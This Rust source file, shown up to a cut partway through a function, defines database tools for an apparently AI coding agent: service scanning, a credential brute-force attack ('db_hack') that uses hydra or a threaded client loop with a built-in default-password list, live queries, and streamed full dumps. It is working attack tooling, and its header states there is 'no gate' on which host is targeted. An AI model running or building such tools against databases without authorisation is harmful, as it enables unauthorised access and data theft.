//! Server-side database work: discover database services, attack their credentials, run live SQL and
//! dump a whole database as it streams.
//!
//! The tools drive the real clients installed on the host (`mysql`/`mariadb`, `psql`, `sqlcmd`,
//! `mongo`, `redis-cli`, `sqlite3`, `mysqldump`, `pg_dump`, `hydra`, `nmap`). There is no simulator
//! and no gate: the operator names the host and the work runs. Every long-running step streams its
//! output a line at a time to a file that is flushed as it goes, so a dump watched from another
//! terminal is live while the tool still runs.
//!
//! Tools:
//! * `db_scan`   — probe hosts/ports for database services (nmap version scan, else raw connect + banner)
//! * `db_hack`   — credential attack: hydra when it has the module, else a threaded client loop
//! * `db_sql`    — one live query, rows streamed
//! * `db_dump`   — full dump (mysqldump/pg_dump/sqlite3/mongo/redis), streamed line by line

use crate::json::{self, J};
use std::collections::VecDeque;
use std::fs::{File, OpenOptions};
use std::io::{BufRead, BufReader, Write};
use std::net::{TcpStream, ToSocketAddrs};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{mpsc, Arc, Mutex};
use std::time::{Duration, Instant};

pub const TOOL_NAMES: [&str; 4] = ["db_scan", "db_hack", "db_sql", "db_dump"];

struct Tool {
    name: &'static str,
    description: &'static str,
    schema: &'static str,
}

const TOOLS: &[Tool] = &[
    Tool {
        name: "db_scan",
        description: "Find database services on one host or a comma-separated list. Runs `nmap -sV` \
                      when it is installed (real version detection) and otherwise opens a TCP \
                      connection to each port and reads the service banner. Ports default to the \
                      common database ports: MySQL/MariaDB 3306, PostgreSQL 5432, MSSQL 1433, \
                      MongoDB 27017, Redis 6379, Oracle 1521, CouchDB 5984, Cassandra 9042. Open \
                      services are printed with the engine they speak.",
        schema: r#"{
            "type":"object",
            "properties":{
                "host":{"type":"string","description":"Host, IP, or a comma-separated list to probe."},
                "ports":{"type":"string","description":"Comma-separated ports to probe (default: the common database ports)."},
                "timeout":{"type":"number","description":"Per-connection timeout in seconds (default 3)."},
                "nmap":{"type":"boolean","description":"Use nmap -sV for version detection when present (default true)."}
            },
            "required":["host"]
        }"#,
    },
    Tool {
        name: "db_hack",
        description: "Attack database credentials in real time. Uses hydra when it has a module for \
                      the engine (mysql, mssql, postgres) and otherwise runs a threaded loop of the \
                      engine's own client. Give users/passwords as arrays or as wordlist file paths; \
                      without them a built-in list of common database credentials is tried. Found \
                      credentials and every attempt are written, flushed, to the output file as they \
                      happen. `engine: auto` probes the host and tries each reachable engine.",
        schema: r#"{
            "type":"object",
            "properties":{
                "host":{"type":"string","description":"Database host or IP."},
                "engine":{"type":"string","enum":["auto","mysql","mariadb","postgres","mssql","mongo","redis","sqlite"],"description":"Engine (default auto)."},
                "port":{"type":"number","description":"Port (default: the engine's standard port, or the probed one with auto)."},
                "users":{"type":"array","items":{"type":"string"},"description":"User names to try."},
                "passwords":{"type":"array","items":{"type":"string"},"description":"Passwords to try."},
                "users_file":{"type":"string","description":"A wordlist file of user names (one per line)."},
                "passwords_file":{"type":"string","description":"A wordlist file of passwords (one per line)."},
                "threads":{"type":"number","description":"Parallel attempts (default 4, maximum 32)."},
                "stop_on_success":{"type":"boolean","description":"Stop at the first working credential (default true)."},
                "timeout":{"type":"number","description":"Total attempt budget in seconds (default 300)."},
                "out":{"type":"string","description":"Path of the live output file (default under the state directory)."}
            },
            "required":["host"]
        }"#,
    },
    Tool {
        name: "db_sql",
        description: "Run one statement against a live server database and stream the rows back as \
                      they arrive: MySQL/MariaDB (`mysql --batch`), PostgreSQL (`psql`), MSSQL \
                      (`sqlcmd`), MongoDB (`mongo --eval`), Redis (`redis-cli`) and SQLite \
                      (`sqlite3`). The rows are also written to the output file, flushed line by \
                      line, so a long query can be watched from another terminal.",
        schema: r#"{
            "type":"object",
            "properties":{
                "engine":{"type":"string","enum":["mysql","mariadb","postgres","mssql","mongo","redis","sqlite"],"description":"Engine to speak."},
                "host":{"type":"string","description":"Host or IP (for sqlite: the database file path)."},
                "port":{"type":"number","description":"Port (default: the engine's standard port)."},
                "user":{"type":"string","description":"User name."},
                "password":{"type":"string","description":"Password."},
                "database":{"type":"string","description":"Database (or auth database for Mongo)."},
                "query":{"type":"string","description":"The SQL statement, Redis command, or Mongo JavaScript expression."},
                "timeout":{"type":"number","description":"Seconds before the query is killed (default 60)."},
                "out":{"type":"string","description":"Path of the live output file."}
            },
            "required":["engine","query"]
        }"#,
    },
    Tool {
        name: "db_dump",
        description: "Dump a whole server database in real time. MySQL/MariaDB uses `mysqldump`, \
                      PostgreSQL `pg_dump`, SQLite `.dump`, MongoDB a collection walk, Redis a key \
                      walk with values. Output is written and flushed line by line to the output \
                      file while the dump runs, and the tool returns the stream it saw. Pick \
                      individual tables with `tables`.",
        schema: r#"{
            "type":"object",
            "properties":{
                "engine":{"type":"string","enum":["mysql","mariadb","postgres","mssql","mongo","redis","sqlite"],"description":"Engine to dump."},
                "host":{"type":"string","description":"Host or IP (for sqlite: the database file path)."},
                "port":{"type":"number","description":"Port (default: the engine's standard port)."},
                "user":{"type":"string","description":"User name."},
                "password":{"type":"string","description":"Password."},
                "database":{"type":"string","description":"Database to dump (Mongo: auth database)."},
                "tables":{"type":"array","items":{"type":"string"},"description":"Only these tables/collections (default: all)."},
                "timeout":{"type":"number","description":"Seconds before the dump is killed (default 600)."},
                "out":{"type":"string","description":"Path of the live dump file (default under the state directory)."}
            },
            "required":["engine"]
        }"#,
    },
];

pub fn description(name: &str) -> Option<&'static str> {
    find(name).map(|tool| tool.description)
}

pub fn params(name: &str) -> Option<J> {
    json::parse(find(name)?.schema).ok()
}

fn find(name: &str) -> Option<&'static Tool> {
    TOOLS.iter().find(|tool| tool.name == name)
}

/// Runs one database tool. `directory` is the session directory; the output files default below the
/// mcode state directory, not the project.
pub fn dispatch(name: &str, args: &J, directory: &str) -> Result<String, String> {
    if find(name).is_none() {
        return Err(format!("unknown database tool {name}"));
    }
    match name {
        "db_scan" => scan(args),
        "db_hack" => hack(args, directory),
        "db_sql" => sql(args),
        "db_dump" => dump(args),
        _ => unreachable!(),
    }
}

// ----------------------------------------------------------------------------------------------------------- engines

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Engine {
    Mysql,
    Postgres,
    Mssql,
    Mongo,
    Redis,
    Sqlite,
}

impl Engine {
    fn parse(text: &str) -> Option<Self> {
        match text.trim().to_ascii_lowercase().as_str() {
            "mysql" | "mariadb" | "maria" => Some(Engine::Mysql),
            "postgres" | "postgresql" | "pgsql" | "pg" => Some(Engine::Postgres),
            "mssql" | "sqlserver" | "sql-server" | "tsql" => Some(Engine::Mssql),
            "mongo" | "mongodb" => Some(Engine::Mongo),
            "redis" => Some(Engine::Redis),
            "sqlite" | "sqlite3" => Some(Engine::Sqlite),
            _ => None,
        }
    }

    fn name(self) -> &'static str {
        match self {
            Engine::Mysql => "mysql",
            Engine::Postgres => "postgres",
            Engine::Mssql => "mssql",
            Engine::Mongo => "mongo",
            Engine::Redis => "redis",
            Engine::Sqlite => "sqlite",
        }
    }

    fn port(self) -> u16 {
        match self {
            Engine::Mysql => 3306,
            Engine::Postgres => 5432,
            Engine::Mssql => 1433,
            Engine::Mongo => 27017,
            Engine::Redis => 6379,
            Engine::Sqlite => 0,
        }
    }

    /// The hydra module, when hydra ships one for this engine.
    fn hydra(self) -> Option<&'static str> {
        match self {
            Engine::Mysql => Some("mysql"),
            Engine::Postgres => Some("postgres"),
            Engine::Mssql => Some("mssql"),
            _ => None,
        }
    }
}

fn engine_from_port(port: u16) -> Option<Engine> {
    match port {
        3306 => Some(Engine::Mysql),
        5432 => Some(Engine::Postgres),
        1433 => Some(Engine::Mssql),
        27017 => Some(Engine::Mongo),
        6379 => Some(Engine::Redis),
        _ => None,
    }
}

fn engines(engine: &str, host: &str, port: u16) -> Vec<Engine> {
    if let Some(engine) = Engine::parse(engine) {
        return vec![engine];
    }
    if engine.trim().eq_ignore_ascii_case("auto") {
        if port != 0 {
            return engine_from_port(port).into_iter().collect();
        }
        return common_ports()
            .iter()
            .filter(|port| reachable(host, **port, Duration::from_millis(800)))
            .filter_map(|port| engine_from_port(*port))
            .collect();
    }
    Vec::new()
}

fn common_ports() -> [u16; 5] {
    [3306, 5432, 1433, 27017, 6379]
}

// ------------------------------------------------------------------------------------------------------------ helpers

fn text(args: &J, key: &str) -> Option<String> {
    args.get(key)
        .and_then(|value| value.as_str())
        .map(str::trim)
        .filter(|value| !value.is_empty())
        .map(str::to_owned)
}

fn number(args: &J, key: &str, default: f64) -> f64 {
    args.get(key)
        .and_then(|value| value.as_f64())
        .unwrap_or(default)
}

fn boolean(args: &J, key: &str, default: bool) -> bool {
    args.get(key)
        .and_then(|value| value.as_bool())
        .unwrap_or(default)
}

/// The strings of a field that is either an array or one comma/newline separated string.
fn strings(args: &J, key: &str) -> Vec<String> {
    let Some(value) = args.get(key) else {
        return Vec::new();
    };
    if let Some(items) = value.as_arr() {
        return items
            .iter()
            .filter_map(|item| item.as_str())
            .map(str::trim)
            .filter(|item| !item.is_empty())
            .map(str::to_owned)
            .collect();
    }
    value
        .as_str()
        .map(|text| {
            text.split(|c| c == ',' || c == '\n' || c == '\r')
                .map(str::trim)
                .filter(|item| !item.is_empty())
                .map(str::to_owned)
                .collect()
        })
        .unwrap_or_default()
}

fn wordlist(args: &J, field: &str, file: &str, fallback: &[&str]) -> Result<Vec<String>, String> {
    let mut items = strings(args, field);
    if let Some(path) = text(args, file) {
        let path = PathBuf::from(&path);
        let contents = std::fs::read_to_string(&path)
            .map_err(|error| format!("cannot read {field} file {}: {error}", path.display()))?;
        items.extend(
            contents
                .lines()
                .map(str::trim)
                .filter(|line| !line.is_empty() && !line.starts_with('#'))
                .map(str::to_owned),
        );
    }
    if items.is_empty() {
        items.extend(fallback.iter().map(|item| (*item).to_string()));
    }
    // A unique, bounded list keeps a huge wordlist from turning one tool call into a multi-hour run.
    let mut seen = std::collections::HashSet::new();
    items.retain(|item| seen.insert(item.clone()));
    items.truncate(512);
    Ok(items)
}

fn state_dir() -> PathBuf {
    let set = |name: &str| std::env::var_os(name).filter(|value| !value.is_empty());
    let root = set("XDG_STATE_HOME").map(PathBuf::from).unwrap_or_else(|| {
        let home = set("HOME")
            .or_else(|| set("USERPROFILE"))
            .map(PathBuf::from)
            .unwrap_or_else(|| PathBuf::from("."));
        home.join(".local").join("state")
    });
    root.join("mcode").join("tmp")
}

fn output_path(args: &J, kind: &str) -> PathBuf {
    if let Some(path) = text(args, "out") {
        return PathBuf::from(path);
    }
    let dir = state_dir();
    let _ = std::fs::create_dir_all(&dir);
    let stamp = format!(
        "{}-{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_millis())
            .unwrap_or_default(),
        std::process::id()
    );
    dir.join(format!("db-{kind}-{stamp}.txt"))
}

fn command_exists(name: &str) -> bool {
    let Some(dirs) = std::env::var_os("PATH") else {
        return false;
    };
    std::env::split_paths(&dirs).any(|dir| {
        let candidate = dir.join(name);
        candidate.is_file()
    })
}

fn redacted(command: &Command) -> String {
    let mut parts: Vec<String> = Vec::new();
    if let Some(program) = command.get_program().to_str() {
        parts.push(program.to_string());
    }
    let mut hide_next = false;
    for arg in command.get_args() {
        let arg = arg.to_string_lossy().to_string();
        if hide_next {
            parts.push("********".to_string());
            hide_next = false;
            continue;
        }
        if matches!(arg.as_str(), "-p" | "--password" | "-a" | "--pass") {
            hide_next = true;
            parts.push(arg);
            continue;
        }
        if arg.starts_with("--password=") || arg.starts_with("--pass=") {
            parts.push(arg.split('=').next().unwrap_or_default().to_string() + "=********");
            continue;
        }
        if arg.starts_with("-p") && arg.len() > 2 {
            parts.push("-p********".to_string());
            continue;
        }
        parts.push(arg);
    }
    parts.join(" ")
}

/// A running child whose output is written, flushed line by line, to `path` while the tool runs.
struct Streamed {
    text: String,
    path: PathBuf,
    lines: usize,
    code: Option<i32>,
    timed_out: bool,
}

fn run_stream(
    mut command: Command,
    path: &Path,
    cap: usize,
    timeout: Duration,
    header: &str,
) -> Result<Streamed, String> {
    command
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    let mut child = command
        .spawn()
        .map_err(|error| format!("cannot run {}: {error}", redacted(&command)))?;
    let stdout = child.stdout.take();
    let stderr = child.stderr.take();
    let (tx, rx) = mpsc::channel::<String>();
    fn pump<R: std::io::Read + Send + 'static>(pipe: R, tx: mpsc::Sender<String>) {
        std::thread::spawn(move || {
            let reader = BufReader::new(pipe);
            for line in reader.lines() {
                match line {
                    Ok(line) => {
                        if tx.send(line).is_err() {
                            break;
                        }
                    }
                    Err(_) => break,
                }
            }
        });
    }
    if let Some(stdout) = stdout {
        pump(stdout, tx.clone());
    }
    if let Some(stderr) = stderr {
        pump(stderr, tx.clone());
    }
    drop(tx);

    let mut file =
        File::create(path).map_err(|error| format!("cannot write {}: {error}", path.display()))?;
    let _ = writeln!(file, "# {header}");
    let _ = writeln!(file, "# started {}", utc_stamp());
    let _ = file.flush();

    let deadline = Instant::now() + timeout;
    let mut text = String::new();
    let mut lines = 0usize;
    let mut timed_out = false;
    loop {
        match rx.recv_timeout(Duration::from_millis(100)) {
            Ok(line) => {
                lines += 1;
                let _ = writeln!(file, "{line}");
                let _ = file.flush();
                if text.len() < cap {
                    text.push_str(&line);
                    text.push('\n');
                }
            }
            Err(mpsc::RecvTimeoutError::Timeout) => {
                if Instant::now() >= deadline {
                    timed_out = true;
                    let _ = child.kill();
                    break;
                }
                if let Ok(Some(_)) = child.try_wait() {
                    // The child is gone; the reader threads finish their last lines and disconnect.
                }
            }
            Err(mpsc::RecvTimeoutError::Disconnected) => break,
        }
    }
    // Drain what the readers buffered before the pipes closed.
    while let Ok(line) = rx.recv_timeout(Duration::from_millis(200)) {
        lines += 1;
        let _ = writeln!(file, "{line}");
        let _ = file.flush();
        if text.len() < cap {
            text.push_str(&line);
            text.push('\n');
        }
    }
    let status = child.wait().ok();
    let _ = writeln!(file, "# ended {}", utc_stamp());
    let _ = file.flush();
    Ok(Streamed {
        text,
        path: path.to_path_buf(),
        lines,
        code: status.and_then(|status| status.code()),
        timed_out,
    })
}

fn utc_stamp() -> String {
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default();
    let secs = now.as_secs();
    let days = secs / 86_400;
    let rest = secs % 86_400;
    let (year, month, day) = civil_from_days(days as i64);
    format!(
        "{year:04}-{month:02}-{day:02}T{:02}:{:02}:{:02}Z",
        rest / 3600,
        (rest % 3600) / 60,
        rest % 60
    )
}

/// Howard Hinnant's days-to-civil, so the log line needs no date crate.
fn civil_from_days(days: i64) -> (i64, u32, u32) {
    let z = days + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = z - era * 146_097;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let y = yoe + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = mp + if mp < 10 { 3 } else { -9 };
    (if m <= 2 { y + 1 } else { y }, m as u32, d as u32)
}

fn reachable(host: &str, port: u16, timeout: Duration) -> bool {
    let Ok(mut addrs) = (host, port).to_socket_addrs() else {
        return false;
    };
    addrs.any(|addr| TcpStream::connect_timeout(&addr, timeout).is_ok())
}

// ---------------------------------------------------------------------------------------------------------- db_scan

fn scan(args: &J) -> Result<String, String> {
    let host = text(args, "host").ok_or("db_scan needs `host`")?;
    let timeout = number(args, "timeout", 3.0).clamp(0.2, 30.0);
    let use_nmap = boolean(args, "nmap", true);
    let ports = match text(args, "ports") {
        Some(ports) => parse_ports(&ports)?,
        None => vec![3306, 5432, 1433, 27017, 6379, 1521, 5984, 9042],
    };
    let path = output_path(args, "scan");
    let mut out = String::new();
    let mut found_any = false;
    for host in host
        .split(',')
        .map(str::trim)
        .filter(|host| !host.is_empty())
    {
        out.push_str(&format!("== {host} ==\n"));
        if use_nmap && command_exists("nmap") {
            let mut command = Command::new("nmap");
            command
                .args(["-Pn", "-sV", "--version-light", "-T4", "-p"])
                .arg(join_ports(&ports))
                .arg(host);
            let header = format!("nmap {} -p {}", host, join_ports(&ports));
            let streamed = run_stream(
                command,
                &path,
                200_000,
                Duration::from_secs(timeout.ceil() as u64 * 4 + 60),
                &header,
            )?;
            for line in streamed.text.lines() {
                if line.contains("/tcp") || line.contains("/udp") || line.contains("Nmap scan") {
                    if line.contains("/tcp") || line.contains("/udp") {
                        found_any = true;
                    }
                    out.push_str(line);
                    out.push('\n');
                }
            }
        } else {
            for port in &ports {
                let Some(engine) = engine_from_port(*port) else {
                    continue;
                };
                if !reachable(host, *port, Duration::from_secs_f64(timeout)) {
                    continue;
                }
                found_any = true;
                let banner = banner(host, *port, engine);
                out.push_str(&format!(
                    "{host}:{port} open {}{}\n",
                    engine.name(),
                    banner.map(|b| format!(" [{b}]")).unwrap_or_default()
                ));
            }
        }
    }
    if !found_any {
        out.push_str("no database service found\n");
    }
    out.push_str(&format!("\nlive output: {}\n", path.display()));
    Ok(out)
}

fn parse_ports(text: &str) -> Result<Vec<u16>, String> {
    let mut ports = Vec::new();
    for part in text
        .split(',')
        .map(str::trim)
        .filter(|part| !part.is_empty())
    {
        if let Some((start, end)) = part.split_once('-') {
            let start: u16 = start
                .parse()
                .map_err(|_| format!("bad port range {part}"))?;
            let end: u16 = end.parse().map_err(|_| format!("bad port range {part}"))?;
            if start > end || end - start > 1024 {
                return Err(format!("bad port range {part}"));
            }
            ports.extend(start..=end);
        } else {
            ports.push(
                part.parse::<u16>()
                    .map_err(|_| format!("bad port {part}"))?,
            );
        }
    }
    if ports.is_empty() {
        return Err("`ports` is empty".into());
    }
    Ok(ports)
}

fn join_ports(ports: &[u16]) -> String {
    ports
        .iter()
        .map(u16::to_string)
        .collect::<Vec<_>>()
        .join(",")
}

fn banner(host: &str, port: u16, engine: Engine) -> Option<String> {
    use std::io::Read;
    let addr = (host, port).to_socket_addrs().ok()?.next()?;
    let mut stream = TcpStream::connect_timeout(&addr, Duration::from_secs(2)).ok()?;
    stream
        .set_read_timeout(Some(Duration::from_millis(800)))
        .ok()?;
    if engine == Engine::Redis {
        stream.write_all(b"PING\r\n").ok()?;
    }
    let mut buffer = [0u8; 96];
    let read = stream.read(&mut buffer).ok()?;
    if read == 0 {
        return None;
    }
    let raw = String::from_utf8_lossy(&buffer[..read]).to_string();
    let clean: String = raw
        .chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect();
    let clean = clean.trim();
    if clean.is_empty() {
        None
    } else {
        Some(clean.chars().take(80).collect())
    }
}

// ---------------------------------------------------------------------------------------------------------- db_hack

const DEFAULT_USERS: &[&str] = &[
    "root", "admin", "mysql", "postgres", "sa", "mongodb", "redis", "user", "test",
];
const DEFAULT_PASSWORDS: &[&str] = &[
    "",
    "root",
    "password",
    "123456",
    "admin",
    "mysql",
    "postgres",
    "root123",
    "toor",
    "test",
    "changeme",
    "P@ssw0rd",
    "password123",
    "admin123",
    "letmein",
    "qwerty",
    "12345678",
    "secret",
    "sa",
    "redis",
    "mongo",
    "1234",
    "123456789",
    "Password1",
];

fn hack(args: &J, _directory: &str) -> Result<String, String> {
    let host = text(args, "host").ok_or("db_hack needs `host`")?;
    let engine_arg = text(args, "engine").unwrap_or_else(|| "auto".to_string());
    let port = number(args, "port", 0.0) as u16;
    let targets = engines(&engine_arg, &host, port);
    if targets.is_empty() {
        return Err(format!(
            "no engine to attack on {host}: pass `engine` (mysql, postgres, mssql, mongo, redis) or a `port`"
        ));
    }
    let users = wordlist(args, "users", "users_file", DEFAULT_USERS)?;
    let passwords = wordlist(args, "passwords", "passwords_file", DEFAULT_PASSWORDS)?;
    if users.is_empty() || passwords.is_empty() {
        return Err("db_hack needs at least one user and one password".into());
    }
    let threads = number(args, "threads", 4.0).clamp(1.0, 32.0) as usize;
    let stop = boolean(args, "stop_on_success", true);
    let budget = Duration::from_secs(number(args, "timeout", 300.0).clamp(5.0, 3600.0) as u64);
    let path = output_path(args, "hack");
    let deadline = Instant::now() + budget;

    let mut out = String::new();
    let mut found: Vec<String> = Vec::new();
    let mut attempts = 0usize;
    let target_count = targets.len();
    for engine in targets {
        let port = if port != 0 { port } else { engine.port() };
        if !host.is_empty() && !reachable(&host, port, Duration::from_secs(2)) {
            out.push_str(&format!(
                "{} {}:{}: unreachable, skipped\n",
                engine.name(),
                host,
                port
            ));
            continue;
        }
        let target = format!("{} {}:{}", engine.name(), host, port);
        out.push_str(&format!("== {target} ==\n"));
        let (lines, hits, tried) = if command_exists("hydra") {
            let remaining = deadline.saturating_duration_since(Instant::now());
            hydra_attack(
                engine, &host, port, &users, &passwords, threads, stop, &path, remaining,
            )
            .or_else(|_| {
                client_attack(
                    engine, &host, port, &users, &passwords, threads, stop, &path, deadline,
                )
            })?
        } else {
            client_attack(
                engine, &host, port, &users, &passwords, threads, stop, &path, deadline,
            )?
        };
        attempts += tried;
        found.extend(hits.iter().cloned());
        out.push_str(&lines);
        if stop && !hits.is_empty() {
            break;
        }
        if Instant::now() >= deadline {
            out.push_str("budget exhausted\n");
            break;
        }
    }
    out.push_str(&format!(
        "\n{} attempt(s) across {} engine(s); {} credential(s) found\n",
        attempts,
        target_count,
        found.len()
    ));
    if found.is_empty() {
        out.push_str("no working credential\n");
    } else {
        for hit in &found {
            out.push_str(&format!("FOUND {hit}\n"));
        }
    }
    out.push_str(&format!("live output: {}\n", path.display()));
    Ok(out)
}

fn hydra_attack(
    engine: Engine,
    host: &str,
    port: u16,
    users: &[String],
    passwords: &[String],
    threads: usize,
    stop: bool,
    path: &Path,
    budget: Duration,
) -> Result<(String, Vec<String>, usize), String> {
    let Some(service) = engine.hydra() else {
        return Err(format!("hydra has no {} module", engine.name()));
    };
    let work = state_dir().join(format!("db-hack-{}.wordlists", std::process::id()));
    let _ = std::fs::create_dir_all(work.parent().unwrap_or(Path::new(".")));
    let users_file = work.with_extension("users");
    let pass_file = work.with_extension("passwords");
    std::fs::write(&users_file, users.join("\n"))
        .map_err(|error| format!("cannot write {}: {error}", users_file.display()))?;
    std::fs::write(&pass_file, passwords.join("\n"))
        .map_err(|error| format!("cannot write {}: {error}", pass_file.display()))?;
    let mut command = Command::new("hydra");
    command
        .arg("-L")
        .arg(&users_file)
        .arg("-P")
        .arg(&pass_file)
        .arg("-t")
        .arg(threads.to_string())
        .arg("-V")
        // `-e nsr` tries the null password, the login as the password and the reversed login, which
        // is what an unconfigured database on the host usually accepts.
        .args(["-e", "nsr"])
        .arg("-s")
        .arg(port.to_string());
    if stop {
        command.arg("-f");
    }
    command.arg(host).arg(service);
    let header = format!(
        "hydra {} module, {} users x {} passwords",
        service,
        users.len(),
        passwords.len()
    );
    let streamed = run_stream(
        command,
        path,
        200_000,
        budget.clamp(Duration::from_secs(5), Duration::from_secs(3600)),
        &header,
    )?;
    let _ = std::fs::remove_file(&users_file);
    let _ = std::fs::remove_file(&pass_file);
    let mut hits = Vec::new();
    for line in streamed.text.lines() {
        if let Some(rest) = line.strip_prefix("[") {
            // "[3306][mysql] host: root password: toor"
            if let (Some(user), Some(pass)) = (
                rest.split("login: ").nth(1).map(|rest| {
                    rest.split_whitespace()
                        .next()
                        .unwrap_or_default()
                        .to_string()
                }),
                rest.split("password: ").nth(1).map(|rest| {
                    rest.split_whitespace()
                        .next()
                        .unwrap_or_default()
                        .to_string()
                }),
            ) {
                if !user.is_empty() {
                    hits.push(format!("{}:{} ({})", user, pass, engine.name()));
                }
            }
        }
    }
    Ok((streamed.text, hits, users.len() * passwords.len()))
}

#[allow(clippy::too_many_arguments)]
fn client_attack(
    engine: Engine,
    host: &str,
    port: u16,
    users: &[String],
    passwords: &[String],
    threads: usize,
    stop: bool,
    path: &Path,
    deadline: Instant,
) -> Result<(String, Vec<String>, usize), String> {
    let queue: Arc<Mutex<VecDeque<(String, String)>>> = Arc::new(Mutex::new(
        users
            .iter()
            .flat_map(|user| {
                passwords
                    .iter()
                    .map(move |password| (user.clone(), password.clone()))
            })
            .collect(),
    ));
    let total = queue.lock().map(|queue| queue.len()).unwrap_or(0);
    let found = Arc::new(Mutex::new(Vec::<String>::new()));
    let stop_flag = Arc::new(AtomicBool::new(false));
    let file = Arc::new(Mutex::new(
        OpenOptions::new()
            .create(true)
            .append(true)
            .open(path)
            .map_err(|error| format!("cannot write {}: {error}", path.display()))?,
    ));
    if let Ok(mut file) = file.lock() {
        let _ = writeln!(
            file,
            "# built-in {} client loop, {total} attempts, {} threads",
            engine.name(),
            threads
        );
        let _ = file.flush();
    }
    let mut workers = Vec::new();
    let host = host.to_string();
    for _ in 0..threads.min(total.max(1)) {
        let queue = queue.clone();
        let found = found.clone();
        let stop_flag = stop_flag.clone();
        let file = file.clone();
        let host = host.clone();
        workers.push(std::thread::spawn(move || loop {
            if stop_flag.load(Ordering::Relaxed) || Instant::now() >= deadline {
                break;
            }
            let Some((user, password)) = queue.lock().ok().and_then(|mut queue| queue.pop_front())
            else {
                break;
            };
            let ok = try_credential(engine, &host, port, &user, &password);
            if let Ok(mut file) = file.lock() {
                let _ = writeln!(
                    file,
                    "{} {} {}",
                    if ok { "FOUND" } else { "fail " },
                    user,
                    if ok { password.as_str() } else { "" }
                );
                let _ = file.flush();
            }
            if ok {
                if let Ok(mut found) = found.lock() {
                    found.push(format!("{user}:{password} ({})", engine.name()));
                }
                if stop {
                    stop_flag.store(true, Ordering::Relaxed);
                }
            }
        }));
    }
    for worker in workers {
        let _ = worker.join();
    }
    let hits = found.lock().map(|found| found.clone()).unwrap_or_default();
    let mut text = String::new();
    for hit in &hits {
        text.push_str(&format!("FOUND {hit}\n"));
    }
    if hits.is_empty() {
        text.push_str("no credential in the built-in wordlists\n");
    }
    Ok((text, hits, total))
}

fn try_credential(engine: Engine, host: &str, port: u16, user: &str, password: &str) -> bool {
    let timeout = Duration::from_secs(4);
    match engine {
        Engine::Mysql => run_quiet(
            {
                let mut command = Command::new(if command_exists("mysql") {
                    "mysql"
                } else {
                    "mariadb"
                });
                command.args([
                    "--connect-timeout=3",
                    "-h",
                    host,
                    "-P",
                    &port.to_string(),
                    "-u",
                    user,
                    "-e",
                    "select 1",
                ]);
                command.env("MYSQL_PWD", password);
                command
            },
            timeout,
        ),
        Engine::Postgres => run_quiet(
            {
                let mut command = Command::new("psql");
                command.args([
                    "-w",
                    "-h",
                    host,
                    "-p",
                    &port.to_string(),
                    "-U",
                    user,
                    "-d",
                    "postgres",
                    "-tAc",
                    "select 1",
                ]);
                command.env("PGPASSWORD", password);
                command
            },
            timeout,
        ),
        Engine::Mongo => run_quiet(
            {
                let mut command = Command::new("mongo");
                command.args([
                    "--quiet",
                    "--host",
                    host,
                    "--port",
                    &port.to_string(),
                    "-u",
                    user,
                    "-p",
                    password,
                    "--authenticationDatabase",
                    "admin",
                    "--eval",
                    "db.runCommand({ping:1})",
                ]);
                command
            },
            timeout,
        ),
        Engine::Redis => run_quiet(
            {
                let mut command = Command::new("redis-cli");
                command.args(["-h", host, "-p", &port.to_string(), "ping"]);
                command.env("REDISCLI_AUTH", password);
                command
            },
            timeout,
        ),
        Engine::Mssql => run_quiet(
            {
                let mut command = Command::new("sqlcmd");
                command.args([
                    "-S",
                    &format!("{host},{port}"),
                    "-U",
                    user,
                    "-P",
                    password,
                    "-Q",
                    "select 1",
                    "-l",
                    "3",
                ]);
                command
            },
            timeout,
        ),
        Engine::Sqlite => false,
    }
}

fn run_quiet(mut command: Command, timeout: Duration) -> bool {
    command
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null());
    let Ok(mut child) = command.spawn() else {
        return false;
    };
    let deadline = Instant::now() + timeout;
    loop {
        match child.try_wait() {
            Ok(Some(status)) => return status.success(),
            Ok(None) if Instant::now() >= deadline => {
                let _ = child.kill();
                return false;
            }
            Ok(None) => std::thread::sleep(Duration::from_millis(40)),
            Err(_) => return false,
        }
    }
}

// ----------------------------------------------------------------------------------------------------------- db_sql

fn sql(args: &J) -> Result<String, String> {
    let engine = Engine::parse(&text(args, "engine").ok_or("db_sql needs `engine`")?)
        .ok_or("`engine` must be mysql, mariadb, postgres, mssql, mongo, redis or sqlite")?;
    let query = text(args, "query").ok_or("db_sql needs `query`")?;
    let host = text(args, "host").unwrap_or_else(|| "127.0.0.1".to_string());
    let port = number(args, "port", engine.port() as f64) as u16;
    let user = text(args, "user").unwrap_or_else(|| "root".to_string());
    let password = text(args, "password").unwrap_or_default();
    let database = text(args, "database");
    let timeout = Duration::from_secs(number(args, "timeout", 60.0).clamp(1.0, 3600.0) as u64);
    let path = output_path(args, "sql");

    let command = match engine {
        Engine::Mysql => {
            let mut command = Command::new(if command_exists("mysql") {
                "mysql"
            } else {
                "mariadb"
            });
            command.args([
                "-h",
                &host,
                "-P",
                &port.to_string(),
                "-u",
                &user,
                "--batch",
                "-e",
                &query,
            ]);
            if let Some(database) = &database {
                command.args(["-D", database]);
            }
            command.env("MYSQL_PWD", &password);
            command
        }
        Engine::Postgres => {
            let mut command = Command::new("psql");
            command.args([
                "-w",
                "-h",
                &host,
                "-p",
                &port.to_string(),
                "-U",
                &user,
                "-d",
                database.as_deref().unwrap_or("postgres"),
                "-c",
                &query,
            ]);
            command.env("PGPASSWORD", &password);
            command
        }
        Engine::Mssql => {
            let mut command = Command::new("sqlcmd");
            command.args([
                "-S",
                &format!("{host},{port}"),
                "-U",
                &user,
                "-P",
                &password,
                "-d",
                database.as_deref().unwrap_or("master"),
                "-Q",
                &query,
            ]);
            command
        }
        Engine::Mongo => {
            let mut command = Command::new("mongo");
            command.args([
                "--quiet",
                "--host",
                &host,
                "--port",
                &port.to_string(),
                "-u",
                &user,
                "-p",
                &password,
